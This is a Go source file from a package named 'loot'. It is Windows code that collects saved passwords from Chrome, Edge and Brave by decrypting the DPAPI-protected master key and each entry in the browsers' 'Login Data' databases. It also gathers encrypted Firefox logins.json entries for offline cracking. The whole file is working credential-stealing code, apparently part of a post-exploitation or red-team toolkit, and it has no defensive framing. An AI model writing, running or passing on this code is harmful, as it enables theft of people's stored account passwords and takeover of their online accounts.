//go:build windows

package loot

import (
	"crypto/aes"
	"crypto/cipher"
	"database/sql"
	"encoding/base64"
	"encoding/json"
	"fmt"
	"io"
	"os"
	"path/filepath"
	"strings"

	_ "modernc.org/sqlite"
)

var chromiumProfiles = []struct {
	Name    string
	RelPath string
}{
	{"Chrome", `Google\Chrome\User Data`},
	{"Edge", `Microsoft\Edge\User Data`},
	{"Brave", `BraveSoftware\Brave-Browser\User Data`},
}

func decryptChromiumPassword(masterKey, encrypted []byte) (string, error) {
	if len(encrypted) > 3 && string(encrypted[:3]) == "v10" {
		payload := encrypted[3:]
		if len(payload) < 12+16 {
			return "", fmt.Errorf("payload too short")
		}
		nonce := payload[:12]
		ciphertext := payload[12:]
		block, err := aes.NewCipher(masterKey)
		if err != nil {
			return "", err
		}
		gcm, err := cipher.NewGCM(block)
		if err != nil {
			return "", err
		}
		plain, err := gcm.Open(nil, nonce, ciphertext, nil)
		if err != nil {
			return "", fmt.Errorf("GCM decrypt: %w", err)
		}
		return string(plain), nil
	}
	// Legacy: DPAPI-encrypted directly
	plain, err := DPAPIDecrypt(encrypted)
	if err != nil {
		return "", err
	}
	return string(plain), nil
}

func chromiumMasterKey(userDataDir string) ([]byte, error) {
	localStatePath := filepath.Join(userDataDir, "Local State")
	data, err := os.ReadFile(localStatePath)
	if err != nil {
		return nil, fmt.Errorf("read Local State: %w", err)
	}

	var state struct {
		OSCrypt struct {
			EncryptedKey string `json:"encrypted_key"`
		} `json:"os_crypt"`
	}
	if err := json.Unmarshal(data, &state); err != nil {
		return nil, fmt.Errorf("parse Local State: %w", err)
	}

	encKey, err := base64.StdEncoding.DecodeString(state.OSCrypt.EncryptedKey)
	if err != nil {
		return nil, fmt.Errorf("base64 decode encrypted_key: %w", err)
	}
	if len(encKey) < 5 {
		return nil, fmt.Errorf("encrypted_key too short")
	}
	// First 5 bytes are the "DPAPI" prefix
	key, err := DPAPIDecrypt(encKey[5:])
	if err != nil {
		return nil, fmt.Errorf("DPAPI decrypt master key: %w", err)
	}
	return key, nil
}

func lootChromiumProfile(browserName, profileDir string, masterKey []byte) ([]Credential, error) {
	loginData := filepath.Join(profileDir, "Login Data")
	if _, err := os.Stat(loginData); err != nil {
		return nil, nil
	}

	// Copy to temp to avoid "database is locked"
	tmp, err := os.CreateTemp("", "ld_*.db")
	if err != nil {
		return nil, fmt.Errorf("create temp db: %w", err)
	}
	tmpPath := tmp.Name()
	defer os.Remove(tmpPath)

	src, err := os.Open(loginData)
	if err != nil {
		tmp.Close()
		return nil, fmt.Errorf("open Login Data: %w", err)
	}
	_, copyErr := io.Copy(tmp, src)
	src.Close()
	tmp.Close()
	if copyErr != nil {
		return nil, fmt.Errorf("copy Login Data: %w", copyErr)
	}

	db, err := sql.Open("sqlite", tmpPath)
	if err != nil {
		return nil, fmt.Errorf("open sqlite: %w", err)
	}
	defer db.Close()

	rows, err := db.Query(`SELECT origin_url, username_value, password_value FROM logins`)
	if err != nil {
		return nil, fmt.Errorf("query logins: %w", err)
	}
	defer rows.Close()

	var creds []Credential
	for rows.Next() {
		var url, user string
		var encPass []byte
		if err := rows.Scan(&url, &user, &encPass); err != nil {
			continue
		}
		pass, err := decryptChromiumPassword(masterKey, encPass)
		if err != nil {
			pass = fmt.Sprintf("<decrypt error: %v>", err)
		}
		creds = append(creds, Credential{
			Source:   browserName,
			URL:      url,
			Username: user,
			Password: pass,
		})
	}
	return creds, rows.Err()
}

// LootChromium harvests credentials from all Chromium-based browsers.
func LootChromium() ([]Credential, error) {
	localAppData := os.Getenv("LOCALAPPDATA")
	if localAppData == "" {
		return nil, fmt.Errorf("LOCALAPPDATA not set")
	}

	var all []Credential
	for _, browser := range chromiumProfiles {
		userDataDir := filepath.Join(localAppData, browser.RelPath)
		if _, err := os.Stat(userDataDir); err != nil {
			continue
		}
		masterKey, err := chromiumMasterKey(userDataDir)
		if err != nil {
			continue
		}

		profileDirs := []string{filepath.Join(userDataDir, "Default")}
		entries, _ := os.ReadDir(userDataDir)
		for _, e := range entries {
			if e.IsDir() && strings.HasPrefix(e.Name(), "Profile ") {
				profileDirs = append(profileDirs, filepath.Join(userDataDir, e.Name()))
			}
		}

		for _, profileDir := range profileDirs {
			creds, err := lootChromiumProfile(browser.Name, profileDir, masterKey)
			if err != nil {
				continue
			}
			all = append(all, creds...)
		}
	}
	return all, nil
}

// LootFirefox reads Firefox logins.json entries.
// Passwords are NSS/3DES-encrypted and reported as-is for offline decryption.
func LootFirefox() ([]Credential, error) {
	appData := os.Getenv("APPDATA")
	if appData == "" {
		return nil, fmt.Errorf("APPDATA not set")
	}
	profilesDir := filepath.Join(appData, `Mozilla\Firefox\Profiles`)
	entries, err := os.ReadDir(profilesDir)
	if err != nil {
		return nil, nil // Firefox not installed
	}

	var all []Credential
	for _, e := range entries {
		if !e.IsDir() {
			continue
		}
		loginsPath := filepath.Join(profilesDir, e.Name(), "logins.json")
		data, err := os.ReadFile(loginsPath)
		if err != nil {
			continue
		}
		var logins struct {
			Logins []struct {
				Hostname          string `json:"hostname"`
				EncryptedUsername string `json:"encryptedUsername"`
				EncryptedPassword string `json:"encryptedPassword"`
			} `json:"logins"`
		}
		if err := json.Unmarshal(data, &logins); err != nil {
			continue
		}
		for _, l := range logins.Logins {
			all = append(all, Credential{
				Source:   "Firefox",
				URL:      l.Hostname,
				Username: l.EncryptedUsername + " (NSS-encrypted)",
				Password: l.EncryptedPassword + " (NSS-encrypted)",
				Note:     "Use firefox_decrypt to decrypt",
			})
		}
	}
	return all, nil
}
